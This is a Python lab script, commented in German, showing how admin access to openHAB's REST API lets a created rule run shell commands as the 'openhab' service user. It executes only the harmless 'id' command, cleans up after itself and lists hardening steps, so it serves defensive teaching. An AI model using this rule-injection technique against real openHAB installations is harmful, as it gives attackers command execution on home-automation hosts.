"""Szenario D: Von der Regel zum Host - nur bis zur Grenze.

Legt (bei ungeschuetztem Admin-Zugriff) eine Regel an, die den harmlosen Befehl
'id' ausfuehrt, um zu zeigen, IN WESSEN KONTEXT Regelcode laeuft. Es wird bewusst
keine Rechteausweitung gezeigt. Entscheidend ist die Erkenntnis: Der Schaden haengt
an den Rechten des Dienstbenutzers 'openhab' - deshalb ist dessen Entrechtung die
wirksamste Einzelmassnahme. Nur im eigenen Labor.

Die Regel wird ueber die REST-API angelegt und am Ende wieder entfernt. Fuer das
Anlegen ist ein Admin-Token noetig (OH_TOKEN).
"""
import requests

from _lab import banner, bestaetige, cfg

REGEL_UID = "lab-demo-kontext"
SKRIPT = (
    'var out = actions.Exec.executeCommandLine('
    'time.Duration.ofSeconds(5), "id");'
    'items.getItem("LAB_Meldung").postUpdate(out);'
)


def kopf(token):
    return {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}


def anlegen(url, token):
    """Legt die Demo-Regel an (Trigger: LAB_Trigger -> ON)."""
    regel = {
        "uid": REGEL_UID,
        "name": "Labor Demo Kontext",
        "triggers": [{
            "id": "1", "type": "core.ItemStateChangeTrigger",
            "configuration": {"itemName": "LAB_Trigger", "state": "ON"},
        }],
        "actions": [{
            "id": "2", "type": "script.ScriptAction",
            "configuration": {"type": "application/javascript", "script": SKRIPT},
        }],
    }
    r = requests.post(f"{url}/rest/rules", json=regel, headers=kopf(token), timeout=5)
    return r.status_code


def ausloesen(url, token):
    requests.post(f"{url}/rest/rules/{REGEL_UID}/runnow",
                  headers=kopf(token), timeout=10)


def meldung(url):
    return requests.get(f"{url}/rest/items/LAB_Meldung/state", timeout=5).text.strip()


def entfernen(url, token):
    requests.delete(f"{url}/rest/rules/{REGEL_UID}", headers=kopf(token), timeout=5)


def main():
    banner("Szenario D - in welchem Kontext laeuft Regelcode?")
    url = cfg("OH_URL_VULN", "http://10.42.0.10:8080")
    token = cfg("OH_TOKEN", "")
    bestaetige(url)
    if not token:
        print("  Kein OH_TOKEN gesetzt - zum Anlegen einer Regel noetig. Abbruch.")
        return

    print("\n[1] Demo-Regel anlegen -> HTTP", anlegen(url, token))
    print("[2] Regel ausloesen ...")
    ausloesen(url, token)
    print("[3] Ergebnis (LAB_Meldung):", meldung(url))
    print("[4] Demo-Regel wieder entfernen")
    entfernen(url, token)
    print("\nErwartung (verwundbar): die Ausgabe von 'id' zeigt den Benutzer 'openhab'.")
    print("Gegenprobe (gehaertet): executeCommandLine ist auf eine Whitelist")
    print("beschraenkt, 'id' wird nicht ausgefuehrt; Admin-Zugriff nur mit Token.")


if __name__ == "__main__":
    main()
